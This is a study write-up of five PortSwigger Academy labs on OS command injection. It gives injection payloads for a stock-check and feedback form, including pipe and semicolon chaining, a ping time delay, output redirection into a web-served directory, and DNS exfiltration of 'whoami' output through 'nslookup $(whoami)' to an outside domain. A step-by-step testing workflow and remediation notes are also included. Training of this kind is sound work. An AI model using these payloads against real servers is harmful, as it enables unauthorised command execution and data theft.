---
layout: default
title: "PortSwigger — OS Command Injection"
permalink: /write-ups/portswigger/os-command-injection/
---

# PortSwigger — OS Command Injection

## Overview

This page documents my notes and write-ups from the **OS Command Injection** module of PortSwigger Web Security Academy.

OS command injection (also called shell injection) is a web vulnerability that lets an attacker execute arbitrary operating system commands on the server running an application. It occurs when an application incorporates user-controllable input into a command passed to a system shell without proper validation or isolation. Because the injected commands run with the privileges of the vulnerable application, a successful attack can lead to full compromise of the server and the data it holds.

A useful way to frame the whole module is the same **oracle** idea that runs through blind SQL injection: any observable signal that reveals whether an injected command executed. The technique changes as the oracle gets harder to read:

- **In-band:** the output of the injected command comes back directly in the HTTP response (the simple case).
- **Blind:** nothing in the response reflects the command, so execution is inferred from a side effect, a time delay, the contents of a file written to a web-served directory, or an out-of-band network interaction.

Two cross-cutting concerns appear in every lab. The first is the **transport**: the injection travels inside an HTTP request, so shell metacharacters must survive the query string or `x-www-form-urlencoded` body before they reach the shell, which drives the choice of metacharacter and the URL encoding applied. The second is the **injection point**: the vulnerability lives wherever user input becomes a command argument, which is not always the field that seems most obvious.

---

## Labs Covered and Main Technique

| # | Lab | Difficulty | Main Technique |
| --- | --- | --- | --- |
| 01 | OS command injection, simple case | Apprentice | Second command via shell metacharacter |
| 02 | Blind OS command injection with time delays | Practitioner | Time delay as the oracle (`ping -c 10`) |
| 03 | Blind OS command injection with output redirection | Practitioner | Redirect output to a web-served directory |
| 04 | Blind OS command injection with out-of-band interaction | Practitioner | OAST / DNS lookup to `oastify.com` |
| 05 | Blind OS command injection with out-of-band data exfiltration | Practitioner | OAST / DNS exfiltration via command substitution (not executed, needs Burp Pro) |

---

# Lab 01 — OS command injection, simple case

## Objective

Execute the `whoami` command to determine the name of the current user, by exploiting a command injection vulnerability in the product stock-checking feature, with the output returned in the response.

## Methodology

Checking the stock of a product produced a request of the form:

```
POST /product/stock
Content-Type: application/x-www-form-urlencoded

productId=1&storeId=1
```

The `productId` and `storeId` values are passed as arguments to a shell command on the server. I sent the request to Burp Repeater and appended a second command to one of the parameters using a shell metacharacter.

The key obstacle is that `&`, the natural choice for chaining commands in a shell, is also the parameter separator in an `x-www-form-urlencoded` body, so a raw `&` would be consumed by the HTTP parser before reaching the shell. I therefore used a metacharacter that does not collide with the body syntax:

```
productId=1&storeId=1| whoami
```

The response returned the current operating system user, solving the lab.

## Finding

The application built a shell command along the lines of `stock-command 1 1`, concatenating the parameter values directly. The `|` character is not a parameter separator inside the body, so it travelled intact to the shell, where it acted as a pipe: the output of the application's own command was piped into `whoami`. Because `whoami` ignores standard input and simply reports the current user, its output appeared in the response.

## Impact

Shell metacharacters are not interchangeable, and this is the first lab that forces that distinction:

| Metacharacter | Behaviour |
| --- | --- |
| `;` | Chains commands sequentially (runs both) |
| `&#124;` | Pipes stdout of the first into stdin of the second |
| `&` | Runs the preceding command in the background |
| `&&` | Runs the second only if the first succeeds |
| `&#124;&#124;` | Runs the second only if the first fails |

The pipe worked here only because `whoami` disregards its standard input, a command that reads stdin (such as `cat` or `grep`) would behave differently. Arbitrary command execution on the host allows an attacker to read files, enumerate the system, move laterally, or fully compromise the server.

## Lesson Learned

User input must never be concatenated into a shell command. The safe approach is to avoid invoking a shell at all and to use platform APIs that pass arguments as a structured array rather than a single string. The choice of metacharacter depends both on the goal (chain, condition, or pipe) and on surviving the HTTP transport without colliding with its syntax.

---

# Lab 02 — Blind OS command injection with time delays

## Objective

Confirm a blind command injection vulnerability in the feedback function, where the command output is not reflected in the response, by causing a 10-second time delay.

## Methodology

The feedback feature submitted a `POST /feedback/submit` request with the fields `csrf`, `name`, `email`, `subject`, and `message`. Because the response did not reflect command output, a command like `whoami` could not be read back. The only reliable channel left was the *time* the response took, a **time-based oracle**.

A key part of this lab was identifying the correct field. My first attempt injected into `message` and produced no delay, that field is only stored or displayed as text and never reaches the shell. The `email` field is the real target, because the application most likely runs a mail-related command with the address as an argument. Injecting there (decoded):

```
email=; ping -c 10 127.0.0.1 ;
```

URL-encoded in transit:

```
email=%3B+ping+-c+10+127.0.0.1+%3B
```

The response was delayed by roughly 10 seconds, solving the lab.

## Finding

`ping -c 10 127.0.0.1` sends one packet per second on Linux, producing a predictable ~10-second delay. Although the command's output was discarded, the delay it introduced was observable in the response time: a slow response proves the command ran, even with no visible output. I validated the same result with two interchangeable payloads, one using `&` on both ends and one using `;`, confirming that the metacharacter choice is free as long as it survives the transport.

## Impact

Blind command injection is as dangerous as the visible case, an attacker can confirm execution and then move to techniques that extract data. The more important lesson of this lab is about the *injection point*: the vulnerability lives where user input feeds a command, not merely where it reaches the backend. Mapping which parameter becomes a command argument is as decisive as the payload itself.

## Lesson Learned

Avoid passing user input to a shell. The practical offensive takeaway is to test each field methodically and use the cheapest universal oracle, time, to confirm execution before investing in an exploitation technique.

---

# Lab 03 — Blind OS command injection with output redirection

## Objective

Execute a command and retrieve its output where the response is mute, by redirecting the output to a file in a directory that can then be read through the web.

## Methodology

With no reflected output, time alone would confirm execution but not retrieve data. The technique is to redirect the output of a command with `>` into a directory that is both writable by the command's user and served statically by the web server, then read the resulting file through the browser.

I identified the mapping between the filesystem and the URL by inspecting how the application loaded product images: the HTML used `src=/image?filename=56.jpg`. This revealed that the static image directory was `/var/www/images/` and that files there were reachable at `/image?filename=...`.

Injection into the `email` field (decoded):

```
email=; whoami > /var/www/images/output.txt ;
```

I then read the output through the image endpoint:

```
GET /image?filename=output.txt
```

The file contained the output of `whoami`, solving the lab.

## Finding

`/var/www/images/` is the web root for the static image path. The filesystem prefix `/var/www/images` does not appear in the URL, it is resolved by the server's mapping, so only the portion after the web root (`output.txt`) is used in the request. Writing output there turned a mute application into a readable channel.

## Impact

It is worth separating two concepts here. An *endpoint* is a logical route handled by application code, output redirection instead requires a *physical directory* that is both writable and served statically. The bridge between them is the filesystem-to-URL mapping, which the attacker must discover. In a real engagement this means fingerprinting the server (default web roots such as `/var/www/html`), checking obvious static directories (`/images`, `/static`, `/uploads`), reading paths leaked in error messages, or enumerating the filesystem through the blind injection itself.

Detection and exploitation are also separate phases: the vulnerability is *detected* with the cheapest oracle (time), and only then is an exploitation technique chosen based on what the environment allows.

## Lesson Learned

Avoid invoking a shell with user input. Defensively, application servers should not expose writable directories that are also served statically, and least privilege limits where an injected command can write.

---

# Lab 04 — Blind OS command injection with out-of-band interaction

## Objective

Trigger a DNS lookup to an external domain, proving a blind injection where the command runs asynchronously, has no effect on the response, and whose output cannot be redirected.

## Methodology

With no in-band oracle available, no reflected output, no redirectable output, asynchronous execution, the only remaining channel is out-of-band (OAST). I injected a command that forces a DNS resolution of a subdomain under `oastify.com`, the Burp Collaborator infrastructure. Injection into the `email` field (decoded):

```
email=; nslookup test.oastify.com ;
```

The lab was marked **Solved** after the submission.

## Finding

`oastify.com` is the Burp Collaborator infrastructure, operated by PortSwigger. When the injected `nslookup` resolves a subdomain under it, the DNS query reaches PortSwigger's own nameservers. Because PortSwigger owns both the lab and the domain, it correlates server-side that the lab instance emitted a DNS lookup, so **no Collaborator client polling is required for this particular lab**. This also explains the lab's firewall rule that only `oastify.com` is permitted: the correlation depends on the query reaching that infrastructure, which is why an arbitrary self-hosted server would not work.

## Impact

OAST is the oracle of last resort. It works even when the application returns nothing and the command runs asynchronously, because it forces the target to open its own outbound network channel to a domain the attacker observes. DNS is the preferred channel because a backend that cannot make outbound HTTP connections can almost always still resolve names, and the lookup escapes many egress firewalls. The instruction to "use the default public Collaborator server" means using a subdomain under `oastify.com`, not necessarily the Professional-only client, which is why this lab is solvable in Burp Suite Community.

## Lesson Learned

Avoid passing user input to a shell. Defensively, database and application servers should not have arbitrary outbound network access (egress filtering, including DNS), which closes the out-of-band channel.

---

# Lab 05 — Blind OS command injection with out-of-band data exfiltration

> **Note:** This lab was studied but not completed on the platform. Unlike Lab 04, where it was enough for the DNS query to arrive, here the exfiltrated username *is* the flag and must be *read* from the Collaborator. Reading those interactions requires the Burp Collaborator client (polling), which is a Burp Suite Professional feature. The concept and payloads are documented below for completeness.

## Objective

Exfiltrate the output of a command (the current username) over an out-of-band channel, by embedding that output inside the subdomain of a triggered DNS lookup.

## Concept

This builds on the OAST mechanism of Lab 04 but carries live command output in the DNS query, using **command substitution**. The shell executes the inner command first, captures its standard output, and substitutes it into the string before running the outer command. The output then travels as the first label of the queried subdomain, so the resolution attempt alone leaks the data.

## Command Substitution Breakdown

```
`whoami`   →  (executes whoami, e.g. "peter")
nslookup `whoami`.SUBDOMAIN.oastify.com
           →  nslookup peter.SUBDOMAIN.oastify.com
```

The shell resolves the backticks (or the equivalent `$(...)`) first, replaces the whole expression with the command's output, and only then runs `nslookup`.

Quoting is central here, and the distinction is easy to get wrong:

| Syntax | Behaviour |
| --- | --- |
| `` `cmd` `` / `$(cmd)` | Command substitution (executes `cmd`) |
| `"..."` | String, but still expands `$VAR`, `$(...)`, and backticks inside |
| `'...'` | Fully literal, blocks all expansion |

Writing `nslookup "whoami".domain` or `nslookup whoami.domain` would send the literal word `whoami`, not the command's output. The `$(...)` form is preferable in practice because it nests without the escaping pain of nested backticks.

## Payload

Injection into the `email` field (decoded):

```
email=; nslookup `whoami`.SUBDOMAIN.oastify.com ;
```

Equivalent and more robust form:

```
email=; nslookup $(whoami).SUBDOMAIN.oastify.com ;
```

In a real engagement the attacker would use a **domain they actually own** (for example `web-attacker.com`), running their own authoritative DNS server and reading the query logs directly, which is where the data is genuinely recovered. With `oastify.com` the attacker does not control the domain, recovering the data depends on the Collaborator client showing the interactions PortSwigger recorded.

## Impact

Out-of-band exfiltration is the most powerful blind technique in the module: it extracts arbitrary command output even when the application is completely mute and output cannot be redirected, and it does so through a channel most defenders do not monitor. A single request can leak a full value, with no binary search and no time measurement.

## Lesson Learned

Avoid invoking a shell with user input, apply egress filtering (including DNS) on application servers. The conceptual takeaway is that OAST is not a property of any single vulnerability class, it is a transversal exfiltration technique. The channel (out-of-band DNS/HTTP) and the principle (embedding data in a subdomain) are identical across SQL injection, command injection, XXE, and SSRF, only the *trigger* differs. In SQL injection on Oracle, the DNS lookup is forced through an XML-parser trick (`EXTRACTVALUE`/XXE) because SQL cannot run OS commands, with direct shell access, `nslookup` plus command substitution is far more direct.

---

# General Takeaways

## Common Patterns Across Labs

Two ideas run through the entire module.

The first is the **oracle**: when the response does not reveal the command output, execution must be inferred from whatever side channel the application leaks. The channel grows harder across the labs, reflected output, a time delay, a file written to a web-served directory, a DNS lookup, but the goal is always the same, confirm execution or read a value through an indirect signal. Separating *confirming execution* from *extracting data* was the single most useful mental model.

The second is the **transport**. The injection travels inside an HTTP request, so a metacharacter that is perfect for the shell is useless if the transport consumes it first. `&` collides with the `x-www-form-urlencoded` parameter separator and must be URL-encoded as `%26`, a space is `%20` (or `+` in a body, where it decodes to a space, but `+` is literal in a header or path), `;` is `%3B`. Characters without special meaning in the transport, such as `-` and `.`, do not need encoding. Encoding the minimum necessary keeps the payload readable and avoids triggering filters unnecessarily.

A third, quieter theme is the **injection point**: the vulnerability lives where user input becomes a command argument (the `email` field feeding a mail command), which is not always the field that seems most obvious (`message`).

## Testing Methodology

My general workflow for OS command injection testing:

1. Identify parameters whose value could plausibly be passed to a shell command: stock checks, mail/feedback functions, file operations, anything that triggers server-side processing.
2. Send the request to Burp Repeater and test one parameter at a time.
3. Inject a shell metacharacter that does not collide with the HTTP transport (`;`, `|`, or a URL-encoded `&`).
4. If output is reflected, confirm execution directly with a command such as `whoami`.
5. If the response is mute, confirm execution with a time delay (`ping -c 10 127.0.0.1` or `sleep 10`).
6. Once injection is confirmed, choose an exploitation technique based on what the environment allows.
7. If a writable, web-served directory exists, redirect output with `>` and read it through the web.
8. If no in-band channel exists, force an out-of-band DNS interaction to a controlled domain.
9. To exfiltrate data out-of-band, embed command output in the subdomain via command substitution (`` `cmd` `` or `$(cmd)`).
10. URL-encode every metacharacter that has meaning in the transport, so the payload reaches the shell intact.

## Remediation Notes

- The most effective defense is to avoid calling out to a system shell with user-controlled input at all.
- Where a command must be run, use safer platform APIs that execute it without a shell interpreter, passing arguments as a structured array rather than a concatenated string.
- Validate input against a strict allow-list of permitted values.
- Treat escaping shell metacharacters as a secondary, not primary, defense.
- Run the application with least privilege, to limit the impact of a successful injection and where it can write.
- Restrict outbound network access (including DNS) from application servers, to close out-of-band channels.

---

# Final Reflection

This module was a progression in confirming and extracting results under increasing constraint. The simple case returns output directly, each blind lab removes a channel, until the application reveals nothing at all and the entire challenge becomes constructing an oracle out of a delay, a file, or a DNS query.

The most transferable insight is that out-of-band exfiltration is not tied to any one vulnerability class, it is a capability of the attacker, and the vulnerability only determines how the channel is triggered. Once that is internalised, the OAST labs here and their SQL injection counterparts collapse into the same pattern applied through a different trigger.

The other lasting lesson is practical rather than conceptual: reasoning across two layers at once, the HTTP transport that carries the input and the shell that interprets it, mattered as much as the injection logic. Choosing a metacharacter that survives the body, encoding only what needs encoding, and finding the field that actually reaches a command caused more dead ends than the payloads themselves, and learning to reason about them was the real value of the module.
